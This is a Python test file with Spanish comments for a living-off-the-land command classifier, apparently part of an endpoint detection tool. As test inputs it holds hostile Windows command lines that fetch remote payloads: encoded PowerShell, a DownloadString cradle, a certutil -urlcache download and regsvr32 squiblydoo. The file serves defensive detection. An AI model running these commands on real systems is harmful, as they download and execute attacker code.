"""Tests del clasificador LOTL de línea de comando (puro, compartido).

`lotl` nació de sacar los patrones *living-off-the-land* de `winpersist` para
que `procwatch` los reuse en procesos vivos. Aquí se prueba el núcleo puro:
`command_flags` (compartido con los arranques) y `classify_live_command` (el
umbral recalibrado para residentes del ROADMAP #14).
"""
from centinel.collectors import lotl
from centinel.collectors.lotl import classify_live_command, command_flags
from centinel.core import Severity


# --------------------------------------------------------- command_flags
def test_command_flags_fuerte_y_debil_se_separan():
    fuertes, debiles = command_flags("powershell -w hidden -enc ABCDEF")
    assert "comando PowerShell codificado en base64" in fuertes
    assert "ventana oculta" in debiles


def test_command_flags_limpio_no_marca_nada():
    assert command_flags(r'"C:\Program Files\App\app.exe" --background') == ([], [])
    assert command_flags("") == ([], [])


def test_command_flags_descarta_debil_esperado_en_tarea():
    # La ventana oculta es normal en una tarea programada: no cuenta ahí.
    _f, debiles = command_flags("powershell -w hidden -c x", "Tarea programada")
    assert debiles == []


# ------------------------------------------------- classify_live_command
def test_live_debil_solo_no_dispara():
    # EL punto de diseño de #14: en un proceso vivo, un patrón débil suelto
    # (ventana oculta, -nop) es ruido y NO debe disparar. Media máquina corre
    # con la ventana oculta.
    reasons, sev = classify_live_command(
        "powershell -w hidden -nop -c Get-Date", "powershell.exe")
    assert reasons == []
    assert sev == int(Severity.INFO)


def test_live_fuerte_en_interprete_es_critico():
    reasons, sev = classify_live_command(
        "powershell -enc SQBFAFgA", "powershell.exe")
    assert sev == int(Severity.CRITICAL)
    assert any("base64" in r for r in reasons)


def test_live_fuerte_en_no_interprete_es_high():
    # El mismo patrón fuerte, pero el binario no es un intérprete conocido:
    # grave, pero no el máximo (no es el abuso clásico de un binario firmado).
    reasons, sev = classify_live_command(
        "miapp.exe iex (New-Object Net.WebClient).DownloadString('http://x')",
        "miapp.exe")
    assert sev == int(Severity.HIGH)
    assert reasons


def test_live_fuerte_arrastra_los_debiles():
    reasons, sev = classify_live_command(
        "powershell -w hidden -enc AAAA", "powershell.exe")
    assert sev == int(Severity.CRITICAL)
    assert any("base64" in r for r in reasons)
    assert "ventana oculta" in reasons   # acompaña, no decide


def test_live_sin_nombre_deduce_el_binario_de_la_linea():
    # Si no llega el `name`, el intérprete se saca del frente del comando.
    reasons, sev = classify_live_command(
        r'"C:\Windows\System32\mshta.exe" javascript:alert(1)')
    assert sev == int(Severity.CRITICAL)
    assert reasons


def test_live_limpio_no_dispara():
    assert classify_live_command("chrome.exe --no-sandbox", "chrome.exe") == \
        ([], int(Severity.INFO))
    assert classify_live_command("", "") == ([], int(Severity.INFO))


def test_certutil_urlcache_dispara():
    reasons, sev = classify_live_command(
        "certutil -urlcache -split -f http://malo/p.exe p.exe", "certutil.exe")
    assert sev == int(Severity.CRITICAL)
    assert any("certutil" in r for r in reasons)


def test_squiblydoo_dispara():
    reasons, sev = classify_live_command(
        "regsvr32 /s /n /u /i:http://malo/x.sct scrobj.dll", "regsvr32.exe")
    assert sev == int(Severity.CRITICAL)
    assert any("squiblydoo" in r for r in reasons)


def test_winpersist_reusa_los_mismos_patrones():
    # Garantía antirregresión: winpersist y procwatch comparten UNA lista. Si
    # alguien la duplicara, este test lo delata.
    from centinel.collectors import winpersist
    assert winpersist._FUERTES is lotl._FUERTES
    assert winpersist.command_flags is lotl.command_flags
